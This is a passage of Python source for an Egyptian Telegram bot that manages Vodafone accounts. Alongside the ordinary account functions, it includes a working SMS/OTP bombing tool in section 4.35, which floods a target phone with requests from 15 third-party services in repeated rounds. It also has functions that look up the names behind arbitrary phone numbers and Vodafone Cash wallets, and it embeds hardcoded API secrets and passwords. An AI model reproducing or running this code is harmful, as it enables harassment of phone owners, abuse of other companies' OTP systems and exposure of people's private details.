    except Exception as exc:  # noqa: BLE001
        logger.warning("[NET_MI] subscription lookup failed: %s", exc)
        return ""
    # الويب بيختار أول inquiry عندها MATRIX_FLAG=Y (isBasic) وبيبعت الـ id بتاعها.
    candidates = [s for s in summaries if s["is_active"] and s["matrix_flag"] == "Y"]
    if not candidates:
        candidates = [s for s in summaries if s["is_active"] and s["is_basic"]]
    if not candidates:
        candidates = [s for s in summaries if s["is_basic"]]
    return candidates[0]["id"] if candidates else ""


async def get_mi_offer(token: str, msisdn: str) -> Optional[Dict[str, Any]]:
    """عرض تجديد باقة MI النشطة (الشهر التاني) من PIM MIProfile، مع fallback للكتالوج."""
    summaries = [s for s in (_mi_profile_summary(i) for i in await _get_mi_profile_items(token, msisdn)) if s]
    if summaries:
        # الباقة الأساسية قد تكون في Grace وقت التجديد، فبنفضّلها حتى لو مش Active.
        basics = [s for s in summaries if s["is_basic"]]
        pool = basics or [s for s in summaries if s["is_active"]] or summaries

        def score(summary: Dict[str, Any]) -> Tuple[int, int, int]:
            return (
                1 if summary["matrix_flag"] == "Y" else 0,
                1 if summary["is_repurchasable"] else 0,
                1 if summary["technical_id"].upper().startswith("MI_") else 0,
            )

        pick = max(pool, key=score)
        return {
            "id": pick["id"],
            "technical_id": pick["technical_id"],
            "encProductId": pick["encProductId"],
            "price_info": {"amountToPay": pick["price"] if pick["price"] not in (None, "") else "—"},
            "renewal_date": pick["renewal_date"],
            "status": pick["status"],
            "name": pick["name"],
            "is_renewal": True,
            "is_basic": pick["is_basic"],
            "is_active": pick["is_active"],
            "is_repurchasable": pick["is_repurchasable"],
            "raw": pick["raw"],
        }

    # fallback: باقة MI من الكتالوج الحي (تفعيل جديد وليس تجديد)
    packages = await get_internet_packages(token, msisdn, "mi")
    flexgrace = [p for p in packages if "FLEXGRACE" in str(p.get("id") or "").upper()]
    if flexgrace:
        pick = flexgrace[-1]
        return {
            "id": pick["id"],
            "technical_id": pick.get("technical_id") or pick["id"],
            "encProductId": pick.get("encProductId"),
            "price_info": {"amountToPay": pick.get("price") or "—"},
            "renewal_date": pick.get("duration") or "",
            "status": "Grace",
            "name": pick.get("name") or pick["id"],
            "is_renewal": False,
            "is_basic": True,
        }
    return None


async def activate_mi_offer(token: str, msisdn: str, offer_data: Dict[str, Any]) -> Dict[str, Any]:
    """تفعيل/تجديد عرض MI بنفس ريكويست productOrder المُجدّد (بدل /orderor القديم)."""
    technical_id = str(offer_data.get("technical_id") or offer_data.get("id") or "").strip()
    enc_product_id = str(offer_data.get("encProductId") or "").strip()
    if not technical_id or not enc_product_id:
        return {"success": False, "message": "❌ بيانات عرض MI غير مكتملة. جرّب تحديث القائمة."}
    package = {
        "id": technical_id,
        "technical_id": technical_id,
        "commercial_id": offer_data.get("id"),
        "encProductId": enc_product_id,
        "name": offer_data.get("name") or "عرض MI",
        "is_renewal": bool(offer_data.get("is_renewal", True)),
        "migration_type": offer_data.get("migration_type") or "",
        "migrate_flag": offer_data.get("migrate_flag") or "",
        "kind": "mi",
    }
    return await activate_internet_package(token, msisdn, package)



async def get_usage_report(token: str, phone: str) -> Dict[str, Any]:
    """تقرير استهلاك الإنترنت من بوابة الويب مع fallback للموبايل."""
    params = {"bucket.product.publicIdentifier": phone, "@type": "aggregated"}
    web_headers = build_web_headers(
        phone, token, lang="AR", referer="https://web.vodafone.com.eg/spa/flexHome"
    )
    status, data, raw = await async_request(
        "GET", f"{VODAFONE_WEB}/usage/usageConsumptionReport",
        headers=web_headers, params=params, timeout=25,
    )
    if status != 200 or not isinstance(data, list):
        mob_headers = build_base_headers(
            {
                "Authorization": f"Bearer {_clean_bearer(token)}",
                "msisdn": phone,
                "api-host": "usageConsumptionHost",
                "useCase": "aggregated",
                "api-version": "v2",
            },
            fingerprint_msisdn=phone,
        )
        status, data, raw = await async_request(
            "GET", f"{VODAFONE_API}/usage/usageConsumptionReport",
            headers=mob_headers, params=params, timeout=25,
        )
    if status != 200:
        return {"success": False, "message": f"فشل جلب الاستهلاك (كود {status})"}

    buckets: List[Dict[str, Any]] = []

    def walk(obj: Any, parent: Any = None) -> None:
        if isinstance(obj, dict):
            if isinstance(obj.get("bucketBalance"), list):
                products = (parent or {}).get("product") if isinstance(parent, dict) else None
                product_name = ""
                if isinstance(products, list):
                    for prod in products:
                        if isinstance(prod, dict) and prod.get("name"):
                            product_name = str(prod["name"])
                            break
                for item in obj["bucketBalance"]:
                    if not isinstance(item, dict):
                        continue
                    rem = item.get("remainingValue") or {}
                    total = item.get("bucketValue") or {}
                    buckets.append(
                        {
                            "name": str(
                                item.get("name")
                                or obj.get("name")
                                or product_name
                                or obj.get("@type")
                                or "باقة"
                            ),
                            "remaining": rem.get("amount") if isinstance(rem, dict) else None,
                            "total": total.get("amount") if isinstance(total, dict) else None,
                            "unit": rem.get("units") if isinstance(rem, dict) else "",
                        }
                    )
            for value in obj.values():
                walk(value, obj)
        elif isinstance(obj, list):
            for item in obj:
                walk(item, parent)

    walk(data)
    return {"success": True, "buckets": buckets[:20], "raw": data}



async def get_active_internet_packages(token: str, phone: str) -> List[Dict[str, Any]]:
    """الباقات النشطة من PIM MIProfile على الويب، مع fallback لطريقة الاشتراكات القديمة."""
    result: List[Dict[str, Any]] = []
    for item in await _get_mi_profile_items(token, phone):
        summary = _mi_profile_summary(item)
        if not summary or not summary["is_active"]:
            continue
        name = summary["name"]
        if not (
            summary["is_basic"]
            or summary["id"].upper().startswith("MI_")
            or any(k in name.upper() for k in ("INTERNET", "PLUS", "EXTREME", "DATA", "GB", "MEGA", "BUNDLE"))
        ):
            continue
        result.append(
            {
                "id": summary["id"],
                "technical_id": summary["technical_id"],
                "encProductId": summary["encProductId"],
                "name": name,
                "status": summary["status"],
                "price": summary["price"],
                "quota": summary["quota"],
                "raw": summary["raw"],
            }
        )
    if result:
        return result

    ok, data = await get_subscriptions(token, phone)
    if not ok:
        return []
    result = []
    for s in parse_subscriptions(data):
        name = s.get("name", "")
        sid = s.get("id", "")
        if any(k in str(name).upper() for k in ("MI", "INTERNET", "PLUS", "EXTREME", "DATA", "GB")) or "MI_" in sid:
            result.append(s)
    return result


async def cancel_internet_package(
    token: str, phone: str, product_id: str, enc_product_id: str = ""
) -> Dict[str, Any]:
    """إلغاء باقة إنترنت عبر productOrder على بوابة الويب، مع fallback للموبايل."""
    summary: Optional[Dict[str, Any]] = None
    for item in await _get_mi_profile_items(token, phone):
        candidate = _mi_profile_summary(item)
        if candidate and candidate["id"] == product_id:
            summary = candidate
            break
    if summary and not enc_product_id:
        enc_product_id = summary["encProductId"]

    web_headers = build_web_headers(phone, token, lang="EN", referer=MI_MANAGEMENT_REFERER)
    characteristics: List[Dict[str, str]] = [
        {"name": "ExecutionType", "value": "Sync"},
        {"name": "LangId", "value": "en"},
    ]
    # الويب بيبعت DropAddons=True مع حذف الباقة الأساسية (MATRIX_FLAG=Y) عشان الإضافات تتحذف معاها.
    if summary and summary["matrix_flag"] == "Y":
        characteristics.append({"name": "DropAddons", "value": "True"})

    product: Dict[str, Any] = {
        "@type": "MI",
        "id": product_id,
        "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
        "characteristic": characteristics,
    }
    if enc_product_id:
        product["encProductId"] = enc_product_id

    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [{"action": "delete", "product": product}],
        "@type": "MIProfile",
    }
    logger.info(
        "[NET_CANCEL] phone=%s id=%s enc=%s",
        mask_phone(phone), product_id, bool(enc_product_id),
    )
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL_WEB, headers=web_headers, json_body=payload, timeout=30
    )
    logger.info("[NET_CANCEL] web status=%s", status)
    if status in (200, 201, 202, 204):
        return {"success": True, "message": "✅ تم إرسال طلب إلغاء الباقة بنجاح."}
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("reason") or data.get("message") or data.get("errorDescription") or "")
        if str(data.get("code") or data.get("errorCode") or "") == "1008" or "success with grace" in reason.lower():
            return {"success": True, "message": "✅ تم إلغاء الباقة بنجاح (Grace)."}
    ok, msg = await cancel_subscription(token, phone, product_id)
    return {"success": ok, "message": msg}


#  القسم 4 (د) : الأدوات الإضافية (تروكولر / كاش / سبام / مكالمات توثيقية / شات)
# ==============================================================================


# ==============================================================================
#  4.33  تروكولر (CallApp + Eyecon)
# ==============================================================================
async def run_trucaller(target_number: str) -> Tuple[bool, str]:
    """البحث عن اسم الرقم عبر CallApp و Eyecon مع رابط واتساب."""
    clean = re.sub(r"\D", "", str(target_number))
    if clean.startswith("20"):
        clean = "0" + clean[2:]
    if len(clean) not in (10, 11):
        return False, "❌ رقم غير صحيح. لازم يكون 11 رقم ويبدأ بـ 01."

    def _sync() -> Tuple[bool, str]:
        try:
            headers = {"User-Agent": "Mozilla/5.0 (Linux; Android 12)", "Connection": "Keep-Alive"}
            name_callapp = "غير متاح"
            try:
                r1 = get_thread_session("api").get(
                    "https://s.callapp.com/callapp-server/csrch",
                    params={
                        "cpn": f"+2{clean}",
                        "myp": "+201026701026",
                        "ibs": "0",
                        "cid": "0",
                        "tk": "0007824515",
                        "cvc": "2204",
                    },
                    headers=headers,
                    timeout=12,
                )
                if r1.status_code == 200:
                    name_callapp = r1.json().get("name", "غير متاح")
            except Exception:
                pass

            names: List[str] = []
            try:
                r2 = get_thread_session("api").get(
                    "https://api.eyecon-app.com/app/getnames.jsp",
                    params={
                        "cli": f"2{clean}",
                        "lang": "en",
                        "is_callerid": "true",
                        "is_ic": "true",
                        "cv": "vc_538_vn_4.0.538_a",
                        "requestApi": "URLconnection",
                        "source": "SocialIdOptionSelectorDialog",
                        "is_search": "true",
                    },
                    headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; x64)", "Accept": "application/json"},
                    timeout=12,
                )
                if r2.status_code == 200:
                    data = r2.json()
                    if isinstance(data, list):
                        names = [i.get("name") for i in data if i.get("name")]
            except Exception:
                pass

            text = f"🔍 *نتيجة البحث عن الرقم:*\n📱 `{target_number}`\n\n"
            text += f"• CallApp: *{name_callapp}*\n"
            if names:
                for i, n in enumerate(names[:3], 1):
                    text += f"• Eyecon ({i}): *{n}*\n"
            else:
                text += "• Eyecon: مفيش أسماء إضافية.\n"
            text += f"\n💬 واتساب: https://wa.me/2{clean}"
            return True, text
        except Exception as exc:  # noqa: BLE001
            return False, f"❌ خطأ: {exc}"

    return await asyncio.to_thread(_sync)


# ==============================================================================
#  4.34  فحص محفظة فودافون كاش
# ==============================================================================
async def search_wallet_owner_service(token: str, sender: str, target: str) -> Optional[str]:
    """البحث عن اسم صاحب محفظة فودافون كاش."""
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {token}",
            "msisdn": sender,
            "api-version": "v2",
            "Connection": "close",
            "X-Request-ID": str(uuid.uuid4()),
        }
    )
    params = {
        "payer.id": sender,
        "$.paymentMethod.relatedParty.id": target,
        "$.amount.value": "1",
        "$.account.type": "Vodafone Consumer",
        "@type": "CashMandate",
    }
    status, data, raw = await async_request(
        "GET", f"{VODAFONE_API}/paymentmng/payment", headers=headers, params=params, timeout=15
    )
    if status != 200:
        return None
    item = None
    if isinstance(data, list) and data:
        item = data[0]
    elif isinstance(data, dict):
        item = data
    if isinstance(item, dict):
        related = (item.get("paymentMethod") or {}).get("relatedParty") or {}
        if isinstance(related, dict) and related.get("name"):
            return str(related["name"])
    return None


async def run_wallet_search(token: str, phone: str, target_number: str) -> Tuple[bool, str]:
    """تشغيل فحص الكاش وإرجاع نتيجة منسّقة."""
    try:
        name = await search_wallet_owner_service(token, phone, target_number)
        text = f"🔍 *نتيجة فحص فودافون كاش:*\n📱 `{target_number}`\n\n"
        if name:
            text += f"👤 الاسم: *{name}*\n✅ الرقم مسجّل وعنده محفظة نشطة."
        else:
            text += "❌ مفيش اسم ظاهر.\n⚠️ يا إما الرقم مش مسجّل في الكاش، يا إما المحفظة مش مفعّلة."
        return True, text
    except Exception as exc:  # noqa: BLE001
        return False, f"❌ خطأ: {exc}"


# ==============================================================================
#  4.35  رسائل OTP / سبام (خدمات متعددة)
# ==============================================================================
UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-G998B) AppleWebKit/537.36 Chrome/141.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Version/17.0 Mobile/15E148 Safari/604.1",
]
def ua():
    return random.choice(UAS)
def rstr(n=8):
    return "".join(random.choices(string.ascii_letters + string.digits, k=n))
def _ok(r):
    return r.status_code in (200, 201, 202)

def sv_4swapp(p):
    try:
        r = requests.get('https://identity.4sw.app/api/account/generateotpforregistration',
            params={'phoneNumber': p}, timeout=10, headers={
            'accept': 'application/json,text/plain,*/*', 'origin': 'https://4sw.app',
            'referer': 'https://4sw.app/', 'user-agent': ua()})
        return _ok(r), r.text[:60], "4sw.app"
    except Exception as e: return False, str(e)[:60], "4sw.app"

def sv_zumrafood(p):
    try:
        r = requests.put('https://api.zumrafood.com/auth/otp-request', timeout=10, json={'mobile': p, 'channel': 'SMS'},
            headers={'accept': 'application/json, text/plain, */*', 'client': 'web',
                     'content-type': 'application/json', 'origin': 'https://www.zumrafood.com',
                     'referer': 'https://www.zumrafood.com/', 'user-agent': ua()})
        return _ok(r), r.text[:60], "ZumraFood"
    except Exception as e: return False, str(e)[:60], "ZumraFood"

def sv_aladwaa(p):
    try:
        name = f"{random.choice(['محمد','أحمد','محمود','خالد','علي'])} {random.choice(['علي','حسن','عبدالله','فاروق'])}"
        r = requests.post('https://aladwaa.com/wp-admin/admin-ajax.php', timeout=10,
            data={'action': 'aladwaa_register_api', 'name': name, 'phone': p, 'type': '1', 'nonce': 'd81773836b'},
            headers={'accept': '*/*', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                     'origin': 'https://aladwaa.com', 'referer': 'https://aladwaa.com/',
                     'user-agent': ua(), 'x-requested-with': 'XMLHttpRequest'})
        return _ok(r), r.text[:60], "Aladwaa"
    except Exception as e: return False, str(e)[:60], "Aladwaa"

def sv_sylndr(p):
    try:
        r = requests.post('https://otp.sylndr.com/api/v1.0/otp/sms/send', timeout=10,
            json={'phone': p, 'language': 'ar'},
            headers={'accept': '*/*', 'content-type': 'application/json', 'origin': 'https://sylndr.com',
                     'referer': 'https://sylndr.com/', 'user-agent': ua()})
        return _ok(r), r.text[:60], "Sylndr_SMS"
    except Exception as e: return False, str(e)[:60], "Sylndr_SMS"

def sv_sylndr_wa(p):
    try:
        r = requests.post('https://otp.sylndr.com/api/v1.0/otp/sms/resend', timeout=15,
            json={'phone': p, 'language': 'ar', 'channel': 'whatsapp'},
            headers={'accept': '*/*', 'content-type': 'application/json', 'origin': 'https://sylndr.com',
                     'referer': 'https://sylndr.com/', 'user-agent': ua()})
        return _ok(r), r.text[:60], "Sylndr_WA"
    except Exception as e: return False, str(e)[:60], "Sylndr_WA"

def sv_tayyiba(p):
    try:
        r = requests.post('https://www.tayyibafarms.com/index.php?route=extension/tmdsms/verifytelephone/chkphonenumber',
            timeout=10, data={'telephone': p}, cookies={'OCSESSID': '9bf4c02574d7429ece6773eafe'},
            headers={'accept': 'application/json, text/javascript, */*; q=0.01',
                     'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                     'origin': 'https://www.tayyibafarms.com', 'referer': 'https://www.tayyibafarms.com/',
                     'user-agent': ua(), 'x-requested-with': 'XMLHttpRequest'})
        return _ok(r), r.text[:60], "TayyibaFarms"
    except Exception as e: return False, str(e)[:60], "TayyibaFarms"

def sv_desertcart(p):
    try:
        r = requests.post('https://www.desertcart.com.eg/api/sessions', timeout=10,
            json={'login': p, 'recaptcha': {'token': 'auto', 'key': 2, 'version': 'V3'},
                  'referral_code': None, 'sign_up_code': None},
            headers={'accept': 'application/vnd.api+json; version:3.0', 'content-type': 'application/json',
                     'origin': 'https://www.desertcart.com.eg', 'referer': 'https://www.desertcart.com.eg/ar',
                     'user-agent': ua(), 'x-locale': 'ar-eg'})
        return _ok(r), r.text[:60], "DesertCart"
    except Exception as e: return False, str(e)[:60], "DesertCart"

def sv_dominos(p):
    try:
        r = requests.post('https://order.golo03.dominos.com/power/otpVerification/_send', timeout=10,
            json={'phoneNumber': p, 'market': 'EGYPT', 'locale': 'ar-EG', 'challenge': 'PHONE'},
            headers={'accept': 'application/json, text/javascript, */*; q=0.01',
                     'content-type': 'application/json; charset=UTF-8', 'dpz-language': 'ar',
                     'dpz-market': 'EGYPT', 'origin': 'https://order.golo03.dominos.com',
                     'referer': 'https://order.golo03.dominos.com/assets/build/xdomain/proxy.html',
                     'user-agent': ua()})
        return _ok(r), r.text[:60], "Dominos"
    except Exception as e: return False, str(e)[:60], "Dominos"

def sv_twist_tv(p):
    try:
        num = p if p.startswith("2") else f"2{p}"
        r = requests.post("https://ev-api.aws.playco.com/api/v1.0/eg/twist/send-otp", timeout=10,
            json={"phoneNumber": num},
            headers={'User-Agent': "Twist TV/StarzAPP(com.twist.tv;build:2032;Android:12)",
                     'Content-Type': 'application/json; charset=UTF-8', 'Client-Type': 'Android'})
        return _ok(r), r.text[:60], "Twist_TV"
    except Exception as e: return False, str(e)[:60], "Twist_TV"

def sv_paymob(p):
    try:
        r = requests.post('https://accept.paymob.com/api/auth/reset_pass/request_otp', timeout=10,
            json={'username': p},
            headers={'accept': 'application/json', 'content-type': 'application/json',
                     'origin': 'https://accept.paymob.com',
                     'referer': 'https://accept.paymob.com/portal2/ar/forgetpassword', 'user-agent': ua()})
        return _ok(r), r.text[:60], "Paymob"
    except Exception as e: return False, str(e)[:60], "Paymob"

def sv_etisalat(p):
    try:
        udid = base64.b64encode(p.encode()).decode()
        url = ('https://www.etisalat.eg/Saytar/rest/quickAccess/site/sendVerCodeQuickAccessV2?'
               'sendVerCodeQuickAccessRequest=%3CsendVerCodeQuickAccessRequest%3E'
               f'%3Cdial%3E{p}%3C/dial%3E%3Cudid%3E{udid}%3C/udid%3E%3C/sendVerCodeQuickAccessRequest%3E')
        r = requests.get(url, timeout=10, headers={
            'Accept': 'application/json, text/plain, */*', 'Content-Type': 'text/xml',
            'Referer': 'https://www.etisalat.eg/eshop2/', 'User-Agent': ua(),
            'applicationName': 'MAB', 'applicationPassword': 'ZFZyqUpqeO9TMhXg4R/9qs0Igwg='})
        return _ok(r), r.text[:60], "Etisalat"
    except Exception as e: return False, str(e)[:60], "Etisalat"

def sv_zumrahub(p):
    try:
        r = requests.put('https://api.zumrahub.com/auth/otp-request/mobile', timeout=10,
            json={'mobile': p, 'channel': 'SMS'},
            headers={'accept': 'application/json, text/plain, */*', 'client': 'web',
                     'content-type': 'application/json', 'origin': 'https://zumrahub.com',
                     'referer': 'https://zumrahub.com/', 'user-agent': ua()})
        return _ok(r), r.text[:60], "Zumrahub"
    except Exception as e: return False, str(e)[:60], "Zumrahub"

def sv_gourmet(p):
    try:
        num = '2' + p if p.startswith('01') and not p.startswith('201') else p
        r = requests.post('https://gourmetegypt.com/customermobile/account/mobilesendcode/', timeout=10,
            data={'mobile_number': num},
            headers={'accept': 'application/json, text/javascript, */*; q=0.01',
                     'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                     'origin': 'https://gourmetegypt.com', 'referer': 'https://gourmetegypt.com/',
                     'user-agent': ua(), 'x-requested-with': 'XMLHttpRequest'})
        return _ok(r), r.text[:60], "Gourmet"
    except Exception as e: return False, str(e)[:60], "Gourmet"

def sv_shoglana(p):
    try:
        r = requests.post("https://small-api.shoglana.com/api/register", timeout=10,
            params={'phone': p, 'fcm_token': "f2LCIDjNTNO-swrHirXfe6...", 'device_type': "android",
                    'country_code': "20", 'country_iso': "EG"},
            files=[('phone', (None, p)), ('fcm_token', (None, 'f2LCIDjNTNO-swrHirXfe6...')),
                   ('device_type', (None, 'android')), ('country_code', (None, '20')),
                   ('country_iso', (None, 'EG'))],
            headers={'User-Agent': "Dart/3.10 (dart:io)", 'Accept': "application/json; charset=UTF-8",
                     'Content-Type': "application/multipart-formdata",
                     'x-private-key': "vmQkYIbMmfxC7bslpBlCDDMzhQjWCAWCRKbNFa5e5iHXu7gUi4KQtkawi01MrZoj"})
        return _ok(r), r.text[:60], "Shoglana"
    except Exception as e: return False, str(e)[:60], "Shoglana"

def sv_twistmena(p):
    try:
        num = ('2' + p) if (p.startswith('01') and len(p) == 11) else p.lstrip('+')
        r = requests.post("https://api.twistmena.com/music/Dlogin/sendCode", timeout=10,
            json={"dial": num, "randomValue": rstr(6)},
            headers={'User-Agent': ua(), 'Content-Type': 'application/json'})
        return _ok(r), r.text[:60], "TwistMena"
    except Exception as e: return False, str(e)[:60], "TwistMena"

SPAM_SERVICES = [
    ("4sw.app", sv_4swapp), ("ZumraFood", sv_zumrafood), ("Aladwaa", sv_aladwaa),
    ("Sylndr_SMS", sv_sylndr), ("Sylndr_WA", sv_sylndr_wa), ("Tayyiba", sv_tayyiba),
    ("DesertCart", sv_desertcart), ("Dominos", sv_dominos), ("TwistTV", sv_twist_tv),
    ("Paymob", sv_paymob), ("Etisalat", sv_etisalat), ("Zumrahub", sv_zumrahub),
    ("Gourmet", sv_gourmet), ("Shoglana", sv_shoglana), ("TwistMena", sv_twistmena),
]


SPAM_STOP_FLAGS: Dict[int, bool] = {}


async def send_all_spam_services(phone: str) -> Tuple[int, int]:
    """إرسال طلب OTP من كل الخدمات بالتوازي."""
    results = await asyncio.gather(
        *[asyncio.to_thread(fn, phone) for _, fn in SPAM_SERVICES], return_exceptions=True
    )

    def _is_ok(r: Any) -> bool:
        if isinstance(r, Exception):
            return False
        if r is True:
            return True
        if isinstance(r, tuple) and r and r[0]:
            return True
        return False

    ok = sum(1 for r in results if _is_ok(r))
    return ok, len(results)


def stop_spam(user_id: int) -> None:
    SPAM_STOP_FLAGS[user_id] = True


def is_spam_stopped(user_id: int) -> bool:
    return SPAM_STOP_FLAGS.get(user_id, False)


async def run_spam_worker(
    user_id: int,
    phone: str,
    count: int,
    delay: float,
    progress_cb: Optional[Any] = None,
) -> Dict[str, Any]:
    """
    عامل إرسال السبام مع إمكانية الإيقاف والتحديث الحيّ.
    progress_cb: دالة async تستقبل (الدورة الحالية، الإجمالي، الناجح، الكلي).
    """
    SPAM_STOP_FLAGS[user_id] = False
    total_ok = 0
    rounds_done = 0
    try:
        for i in range(count):
            if SPAM_STOP_FLAGS.get(user_id):
                break
            ok, total = await send_all_spam_services(phone)
            total_ok += ok
            rounds_done = i + 1
            if progress_cb:
                try:
                    await progress_cb(rounds_done, count, ok, total)
                except Exception:
                    pass
            if i < count - 1:
                await asyncio.sleep(delay)
        stopped = SPAM_STOP_FLAGS.get(user_id, False)
        return {
            "success": True,
            "stopped": stopped,
            "rounds": rounds_done,
            "total_ok": total_ok,
            "message": (
                "⏹️ تم إيقاف الإرسال يدوياً."
                if stopped
                else f"✅ تم إرسال {rounds_done} دورة ({total_ok} رسالة ناجحة)."
            ),
        }
    finally:
        SPAM_STOP_FLAGS.pop(user_id, None)


# ==============================================================================
#  4.36  المكالمات التوثيقية
# ==============================================================================
async def activate_verification_service(token: str, msisdn: str) -> Dict[str, Any]:
    """تفعيل خدمة المكالمات التوثيقية."""
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {token}",
            "msisdn": msisdn,
            "api-version": "v2",
        }
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "add",
                "product": {
                    "characteristic": [
                        {"name": "LangId", "value": "ar"},
                        {"name": "ExecutionType", "value": "Sync"},
                    ],
                    "id": "TwoFactorAuthentication_Service",
                    "relatedParty": [{"id": msisdn, "name": "MSISDN", "role": "Subscriber"}],
                },
            }
        ],
        "@type": "TwoFactorAuthentication",
    }
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=30
    )
    if status in (200, 201, 202):
        return {"success": True, "message": "✅ تم تفعيل المكالمات التوثيقية بنجاح 🔐"}
    return {"success": False, "message": f"❌ فشل التفعيل (كود {status})"}


# ==============================================================================
#  4.37  الشات المباشر مع خدمة العملاء (DirectLine)
# ==============================================================================
DIRECTLINE_CONVERSATIONS_URL = "https://directline.botframework.com/v3/directline/conversations"
DIRECTLINE_FLEX_SECRET = (
    "bearer 7VqhNfk1ACCccW0oSDwOep0X24CjeQT0G6JeRjQ57q2YC43TD55WJQQJ99BAACi5Ypz"
    "AArohAAABAZBS2OUK.9QyPOjki2k0iTUx3WfgTtZBhgjlb4PelXro2aR1KInMTXqNeivILJQQJ"
    "99BAACi5YpzAArohAAABAZBS2LRR"
)
CHAT_APP_USER_AGENT = "vodafoneandroid"
CHAT_APP_VERSION = "2026.4.1"
CHAT_APP_BUILD = "1139"


async def start_live_chat(token: str, phone: str) -> Optional[Dict[str, Any]]:
    """بدء محادثة DirectLine مع خدمة عملاء فودافون."""
    fp = get_sticky_fingerprint(phone)
    body = {
        "id": f"{int(time.time() * 1000)}",
        "channel": "directline",
        "language": "ar",
        "os": fp["os_version"],
        "profileRatePlan": "flex",
        "isNativeEshopSupported": True,
        "jwtToken": token,
        "digitalAddress": phone,
        "isEshopDemo": False,
    }
    headers = {
        "Authorization": DIRECTLINE_FLEX_SECRET,
        "Content-Type": "application/json",
        "User-Agent": CHAT_APP_USER_AGENT,
        "Origin": "https://web.vodafone.com.eg",
        "Referer": "https://web.vodafone.com.eg/",
        "X-Requested-With": "com.emeint.android.myservices",
    }
    status, data, raw = await async_request(
        "POST", DIRECTLINE_CONVERSATIONS_URL, headers=headers, json_body=body, timeout=25
    )
    if status in (200, 201) and isinstance(data, dict) and data.get("conversationId"):
        return {
            "conversation_id": data["conversationId"],
            "conversation_token": data.get("token", ""),
            "stream_url": data.get("streamUrl", ""),
            "watermark": "",
        }
    logger.warning(f"start_live_chat failed: {status} {raw[:200]}")
    return None


async def send_chat_message(chat: Dict[str, Any], text: str, phone: str = "") -> bool:
    """إرسال رسالة في محادثة DirectLine."""
    url = f"{DIRECTLINE_CONVERSATIONS_URL}/{chat['conversation_id']}/activities"
    headers = {
        "Authorization": f"Bearer {chat.get('conversation_token') or DIRECTLINE_FLEX_SECRET}",
        "Content-Type": "application/json",
        "User-Agent": CHAT_APP_USER_AGENT,
    }
    body = {
        "type": "message",
        "from": {"id": f"user_{phone or 'telegram'}", "name": phone or "User"},
        "text": text,
        "locale": "ar",
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=body, timeout=20)
    return status in (200, 201, 202)


async def poll_chat_messages(chat: Dict[str, Any]) -> List[Dict[str, str]]:
    """سحب رسائل البوت/الموظف الجديدة من DirectLine."""
    url = f"{DIRECTLINE_CONVERSATIONS_URL}/{chat['conversation_id']}/activities"
    params = {}
    if chat.get("watermark"):
        params["watermark"] = chat["watermark"]
    headers = {
        "Authorization": f"Bearer {chat.get('conversation_token') or DIRECTLINE_FLEX_SECRET}",
        "User-Agent": CHAT_APP_USER_AGENT,
    }
    status, data, raw = await async_request("GET", url, headers=headers, params=params, timeout=20)
    if status != 200 or not isinstance(data, dict):
        return []
    chat["watermark"] = data.get("watermark", chat.get("watermark", ""))
    messages: List[Dict[str, str]] = []
    for act in data.get("activities") or []:
        if not isinstance(act, dict):
            continue
        if act.get("type") != "message":
            continue
        sender = (act.get("from") or {}).get("id", "")
        if sender.startswith("user_"):
            continue
        text = clean_html_text(act.get("text") or "")
        if text:
            messages.append({"from": (act.get("from") or {}).get("name", "خدمة العملاء"), "text": text})
    return messages


# ==============================================================================
#  القسم 5 : المهام المجدولة والخلفية (Background Schedulers)
# ==============================================================================
"""
المهام:
  1) 12:01  — تنفيذ خصومات فليكس المحجوزة يومياً
  2) 00:05  — تثبيت الخصم التلقائي لأرقام المالك
  3) كل 20 دقيقة — تجديد التوكنات قبل انتهائها (Zero-Logout)
  4) كل ساعة — تنظيف كلمات المرور المنتهية + إشعارات الاشتراكات
"""

SCHEDULER_STATE = {
    "last_1201_date": "",
    "last_0005_date": "",
    "last_hourly": "",
}


async def _notify_user(app: Application, user_id: int, text: str, markup: Optional[InlineKeyboardMarkup] = None) -> None:
    """إرسال إشعار آمن للمستخدم بدون تعطيل المهمة."""
    try:
        await app.bot.send_message(
            chat_id=user_id, text=text, reply_markup=markup, parse_mode=ParseMode.MARKDOWN
        )
    except Exception as exc:  # noqa: BLE001
        logger.debug(f"notify_user {user_id} failed: {exc}")


# ==============================================================================
#  5.1  مهمة الساعة 12:01 — تنفيذ خصومات فليكس المحجوزة
# ==============================================================================
async def execute_scheduled_discounts(app: Application) -> None:
    """تنفيذ كل الخصومات المحجوزة اللي معادها النهاردة."""
    pending = get_pending_discounts()
    if not pending:
        return
    logger.info(f"⏰ 12:01 — بدء تنفيذ {len(pending)} خصم محجوز")

    for item in pending:
        user_id = int(item["telegram_id"])
        phone = item["phone"]
        try:
            offer = json.loads(item.get("offer_json") or "{}")
        except Exception:
            offer = {}

        try:
            password = get_saved_password(user_id, phone)
            if not password:
                update_discount_status(user_id, phone, "failed", "لا توجد كلمة مرور محفوظة")
                await _notify_user(
                    app, user_id, f"❌ فشل تنفيذ الخصم لرقم `{phone}`\nالسبب: كلمة المرور غير محفوظة."
                )
                continue

            login_data = await login_for_flex_discount(phone, password)
            if not login_data:
                update_discount_status(user_id, phone, "failed", "فشل تسجيل الدخول")
                continue

            result = await purchase_flex_discount_offer(login_data, offer)
            status = "done" if result.get("success") else "failed"
            update_discount_status(user_id, phone, status, result.get("message", ""))
            log_action(user_id, "SCHEDULED_DISCOUNT", f"{mask_phone(phone)} => {status}")

            await _notify_user(
                app,
                user_id,
                f"⏰ *نتيجة الخصم المجدول*\n"
                f"📱 الرقم: `{phone}`\n"
